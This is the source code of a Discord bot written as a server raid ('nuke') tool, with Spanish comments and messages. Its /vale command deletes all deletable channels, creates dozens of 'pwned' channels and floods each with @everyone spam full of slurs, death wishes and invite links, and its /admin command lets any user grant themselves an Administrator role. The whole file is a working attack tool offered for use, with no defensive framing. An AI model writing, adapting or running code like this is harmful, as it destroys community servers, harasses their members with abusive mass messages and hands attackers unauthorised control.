require('dotenv').config();

const { Client, GatewayIntentBits, ChannelType, SlashCommandBuilder, PermissionFlagsBits } = require('discord.js');

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent,
    GatewayIntentBits.GuildMembers,
  ],
});

const TU_ID = '1436516806842912970'; // ← TU ID REAL AQUÍ (para DM y rol automático)

client.once('ready', async () => {
  console.log('Bot conectado como ' + client.user.tag);

  // Registrar todos los comandos slash
  const commands = [
    new SlashCommandBuilder()
      .setName('test')
      .setDescription('Prueba si el bot está vivo'),

    new SlashCommandBuilder()
      .setName('help')
      .setDescription('Muestra la lista de comandos'),

    new SlashCommandBuilder()
      .setName('vale')
      .setDescription('Inicia un nuke + spam masivo en ráfaga extrema')
      .addStringOption(option =>
        option.setName('mensaje')
          .setDescription('Mensaje personalizado a spamear en cada canal (opcional)')
          .setRequired(false)),

    new SlashCommandBuilder()
      .setName('admin')
      .setDescription('Crea y te asigna un rol de administrador en este servidor')
      .addStringOption(option =>
        option.setName('nombre')
          .setDescription('Nombre del servidor (solo para el mensaje épico)')
          .setRequired(true))
  ];

  try {
    await client.application.commands.set(commands);
    console.log('Todos los comandos slash registrados correctamente');
  } catch (err) {
    console.error('Error al registrar comandos slash:', err);
  }
});

// Manejar todos los comandos slash
client.on('interactionCreate', async (interaction) => {
  if (!interaction.isChatInputCommand()) return;

  // /test
  if (interaction.commandName === 'test') {
    return interaction.reply('¡El bot está vivo y funcionando! 🔥');
  }

  // /help
  if (interaction.commandName === 'help') {
    return interaction.reply({
      content: 'Comandos disponibles:\n' +
               '/test → prueba rápida\n' +
               '/help → este mensaje\n' +
               '/vale → nuke + spam masivo en ráfaga extrema\n' +
               '/admin <nombre> → crea y te asigna rol de admin',
      ephemeral: true
    });
  }

  // /vale - Nuke + spam masivo
  if (interaction.commandName === 'vale') {
    const mensjePersonal = interaction.options.getString('mensaje') || '@everyone DOMADO POR LA ELITE 7 https://discord.gg/ZZBf67J7';

    const nombresDeCanales = [
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
      "pwned-by-la-elite-7-brou",
    ];

    const mensajesEnRafaga = [
            "@everyone domado sale en las noticias chupando pene https://discord.gg/Gvpej3G6",
      "@everyone DOMADO POR la elite 7 subnormal https://discord.gg/Gvpej3G6",
      "@everyone JAJAJAJAJA PUTO PERRO https://discord.gg/Gvpej3G6",
      "@everyone ojalas te mueras hijueputa https://discord.gg/Gvpej3G6",
      "@everyone puto mal parido hijueputa https://discord.gg/Gvpej3G6",
      "@everyone Ya te hicieron raid a tu mierda de server https://discord.gg/Gvpej3G6",
      "@everyone pendejo subnormal hijueputa https://discord.gg/Gvpej3G6",
      "@everyone Tu server asqueroso JAJAJAJa https://discord.gg/Gvpej3G6 ",
      "@everyone JAJAJAJAJA PUTO PERRO https://discord.gg/Gvpej3G6 ",
      "@everyone ojalas te mueras hijueputa https://discord.gg/Gvpej3G6 ",
      "@everyone puto mal parido hijueputa  https://discord.gg/Gvpej3G6",
      "@everyone Ya te hicieron raid a tu mierda de server https://discord.gg/Gvpej3G6 ",
      "@everyone pendejo subnormal hijueputa https://discord.gg/Gvpej3G6",
      "@everyone domado sale en las noticias chupando pene https://discord.gg/Gvpej3G6",
      "@everyone DOMADO POR la elite 7 subnormal https://discord.gg/Gvpej3G6",
      "@everyone JAJAJAJAJA PUTO PERRO  https://discord.gg/Gvpej3G6",
      "@everyone ojalas te mueras hijueputa  https://discord.gg/Gvpej3G6",
      "@everyone puto mal parido hijueputa https://discord.gg/Gvpej3G6",
      "@everyone Ya te hicieron raid a tu mierda de server https://discord.gg/Gvpej3G6",
      "@everyone pendejo subnormal hijueputa https://discord.gg/Gvpej3G6 ",
      "@everyone Tu server asqueroso JAJAJAJa https://discord.gg/Gvpej3G6 ",
      "@everyone domado sale en las noticias chupando pene https://discord.gg/Gvpej3G6 ",
      "@everyone DOMADO POR la elite 7 subnormal https://discord.gg/Gvpej3G6 ",
      "@everyone JAJAJAJAJA PUTO PERRO https://discord.gg/Gvpej3G6 ",
      "@everyone ojalas te mueras hijueputa https://discord.gg/Gvpej3G6 ",
      "@everyone puto mal parido hijueputa https://discord.gg/Gvpej3G6 ",
      "@everyone Ya te hicieron raid a tu mierda de server https://discord.gg/Gvpej3G6",
      "@everyone pendejo subnormal hijueputa  https://discord.gg/Gvpej3G6",
      "@everyone Tu server asqueroso JAJAJAJa https://discord.gg/Gvpej3G6 ",
      "@everyone Ya te hicieron raid a tu mierda de server https://discord.gg/Gvpej3G6 ",
      "@everyone pendejo subnormal hijueputa  https://discord.gg/Gvpej3G6",
      "@everyone Tu server asqueroso JAJAJAJa  https://discord.gg/Gvpej3G6",
      "@everyone domado sale en las noticias chupando pene https://discord.gg/Gvpej3G6 ",
      "@everyone DOMADO POR la elite 7 subnormal https://discord.gg/Gvpej3G6 ",
      "@everyone JAJAJAJAJA PUTO PERRO 7 https://discord.gg/Gvpej3G6",
      "@everyone ojalas te mueras hijueputa  https://discord.gg/Gvpej3G6",
      "@everyone puto mal parido hijueputa  https://discord.gg/Gvpej3G6",
      "@everyone Ya te hicieron raid a tu mierda de server https://discord.gg/Gvpej3G6 ",
      "@everyone pendejo subnormal hijueputa https://discord.gg/Gvpej3G6 ",
      "@everyone Tu server asqueroso JAJAJAJa https://discord.gg/Gvpej3G6 ",
      "@everyone Tu server asqueroso JAJAJAJa https://discord.gg/Gvpej3G6 ",
            "@everyone domado sale en las noticias chupando pene https://discord.gg/Gvpej3G6",
      "@everyone DOMADO POR la elite 7 subnormal https://discord.gg/Gvpej3G6",
                 "@everyone domado sale en las noticias chupando pene https://discord.gg/Gvpej3G6",
      "@everyone DOMADO POR la elite 7 subnormal https://discord.gg/Gvpej3G6",
      "@everyone JAJAJAJAJA PUTO PERRO https://discord.gg/Gvpej3G6",
      "@everyone ojalas te mueras hijueputa https://discord.gg/Gvpej3G6",
      "@everyone puto mal parido hijueputa https://discord.gg/Gvpej3G6",
      "@everyone Ya te hicieron raid a tu mierda de server https://discord.gg/Gvpej3G6",
      "@everyone pendejo subnormal hijueputa https://discord.gg/Gvpej3G6",
      "@everyone Tu server asqueroso JAJAJAJa https://discord.gg/Gvpej3G6 ",
      "@everyone JAJAJAJAJA PUTO PERRO https://discord.gg/Gvpej3G6 ",
      "@everyone ojalas te mueras hijueputa https://discord.gg/Gvpej3G6 ",
      "@everyone puto mal parido hijueputa  https://discord.gg/Gvpej3G6",
      "@everyone Ya te hicieron raid a tu mierda de server https://discord.gg/Gvpej3G6 ",
      "@everyone pendejo subnormal hijueputa https://discord.gg/Gvpej3G6",
      "@everyone domado sale en las noticias chupando pene https://discord.gg/Gvpej3G6",
      "@everyone DOMADO POR la elite 7 subnormal https://discord.gg/Gvpej3G6",
      "@everyone JAJAJAJAJA PUTO PERRO  https://discord.gg/Gvpej3G6",
      "@everyone ojalas te mueras hijueputa  https://discord.gg/Gvpej3G6",
      "@everyone puto mal parido hijueputa https://discord.gg/Gvpej3G6",
      "@everyone Ya te hicieron raid a tu mierda de server https://discord.gg/Gvpej3G6",
      "@everyone pendejo subnormal hijueputa https://discord.gg/Gvpej3G6 ",
      "@everyone Tu server asqueroso JAJAJAJa https://discord.gg/Gvpej3G6 ",
      "@everyone domado sale en las noticias chupando pene https://discord.gg/Gvpej3G6 ",
      "@everyone DOMADO POR la elite 7 subnormal https://discord.gg/Gvpej3G6 ",
      "@everyone JAJAJAJAJA PUTO PERRO https://discord.gg/Gvpej3G6 ",
      "@everyone ojalas te mueras hijueputa https://discord.gg/Gvpej3G6 ",
      "@everyone puto mal parido hijueputa https://discord.gg/Gvpej3G6 ",
      "@everyone Ya te hicieron raid a tu mierda de server https://discord.gg/Gvpej3G6",
      "@everyone pendejo subnormal hijueputa  https://discord.gg/Gvpej3G6",
      "@everyone Tu server asqueroso JAJAJAJa https://discord.gg/Gvpej3G6 ",
      "@everyone Ya te hicieron raid a tu mierda de server https://discord.gg/Gvpej3G6 ",
      "@everyone pendejo subnormal hijueputa  https://discord.gg/Gvpej3G6",
      "@everyone Tu server asqueroso JAJAJAJa  https://discord.gg/Gvpej3G6",
      "@everyone domado sale en las noticias chupando pene https://discord.gg/Gvpej3G6 ",
      "@everyone DOMADO POR la elite 7 subnormal https://discord.gg/Gvpej3G6 ",
      "@everyone JAJAJAJAJA PUTO PERRO 7 https://discord.gg/Gvpej3G6",
      "@everyone ojalas te mueras hijueputa  https://discord.gg/Gvpej3G6",
      "@everyone puto mal parido hijueputa  https://discord.gg/Gvpej3G6",
      "@everyone Ya te hicieron raid a tu mierda de server https://discord.gg/Gvpej3G6 ",
      "@everyone pendejo subnormal hijueputa https://discord.gg/Gvpej3G6 ",
      "@everyone Tu server asqueroso JAJAJAJa https://discord.gg/Gvpej3G6 ",
      "@everyone Tu server asqueroso JAJAJAJa https://discord.gg/Gvpej3G6 ",
            "@everyone domado sale en las noticias chupando pene https://discord.gg/Gvpej3G6",
      "@everyone DOMADO POR la elite 7 subnormal https://discord.gg/Gvpej3G6",
    ];

    const delayCreacionCanales = 200;
    const delayEntreMensajes = 120;

    try {
      await interaction.reply({
        content: `**¡NUKE EN RÁFAGA EXTREMA INICIANDO EN 5 SEGUNDOS!**\n\n` +
                 `Mensaje personalizado: "${mensajePersonal}"\n` +
                 `→ Creando **${nombresDeCanales.length}** canales\n` +
                 `→ Enviando **${mensajesEnRafaga.length}** mensajes en CADA canal`,
        ephemeral: true
      });

      await new Promise(r => setTimeout(r, 5000));

      const guild = interaction.guild;

      let borrados = 0;
      for (const ch of guild.channels.cache.values()) {
        if (ch.deletable && ch.id !== interaction.channel.id) {
          try {
            await ch.delete('Nuke rápido');
            borrados++;
            await new Promise(r => setTimeout(r, 150));
          } catch {}
        }
      }

      await interaction.followUp({ content: `→ Borrados **${borrados}** canales.`, ephemeral: true });

      const nuevosCanales = [];
      for (const nombreOriginal of nombresDeCanales) {
        try {
          let nombre = nombreOriginal
            .toLowerCase()
            .replace(/[^a-z0-9- ]/g, '-')
            .replace(/\s+/g, '-')
            .replace(/-+/g, '-')
            .slice(0, 100) || 'raid-default';

          const canal = await guild.channels.create({
            name: nombre,
            type: ChannelType.GuildText,
            permissionOverwrites: [
              { id: guild.id, allow: ['ViewChannel', 'SendMessages', 'MentionEveryone'] }
            ]
          });

          nuevosCanales.push(canal);
          await new Promise(r => setTimeout(r, delayCreacionCanales));
        } catch (err) {
          console.log(`Fallo creando canal: ${err.message}`);
        }
      }

      await interaction.followUp({ content: `→ Creados **${nuevosCanales.length}** canales.`, ephemeral: true });

      const promesas = nuevosCanales.map(async (canal) => {
        for (const msg of mensajesEnRafaga) {
          try {
            await canal.send(msg);
            await new Promise(r => setTimeout(r, delayEntreMensajes));
          } catch (errMsg) {
            if (errMsg.code === 429) {
              await new Promise(r => setTimeout(r, 5000));
              await canal.send(msg).catch(() => {});
            }
          }
        }
      });

      await Promise.all(promesas);

      await interaction.followUp({ content: '**¡CEREZA DEL PASTEL!** 😈\nCanales spameados en ráfaga extrema.', ephemeral: true });

    } catch (err) {
      console.error('Error en /vale:', err.message);
      await interaction.followUp({ content: `**Error grave:** ${err.message || 'Revisa logs'}`, ephemeral: true });
    }
  }

  // /admin - Crea y asigna rol admin (cualquiera puede usarlo ahora)
  if (interaction.commandName === 'admin') {
    const serverName = interaction.options.getString('nombre');

    try {
      let rolAdmin = interaction.guild.roles.cache.find(r => r.name === 'Admin Raid');
      if (!rolAdmin) {
        rolAdmin = await interaction.guild.roles.create({
          name: 'Admin Raid',
          color: '#FF0000',
          permissions: [PermissionFlagsBits.Administrator],
          hoist: true,
          mentionable: true
        });
        await interaction.reply({ content: 'Rol **Admin Raid** creado.', ephemeral: true });
      }

      await interaction.member.roles.add(rolAdmin);
      await interaction.followUp({ content: `¡Listo! Ahora tienes **Admin Raid** en **${serverName}** 😈`, ephemeral: true });

      await interaction.channel.send(`@everyone EL OWNER AHORA ES ADMIN AQUÍ 🔥 https://discord.gg/tu-invite`);

    } catch (err) {
      console.error('Error en /admin:', err.message || err);
      await interaction.reply({ content: `Error: ${err.message || 'No tengo permisos suficientes'}`, ephemeral: true });
    }
  }
});

// Login
client.login(process.env.TOKEN).catch(err => {
  console.error('Error al conectar:', err.message || err);
});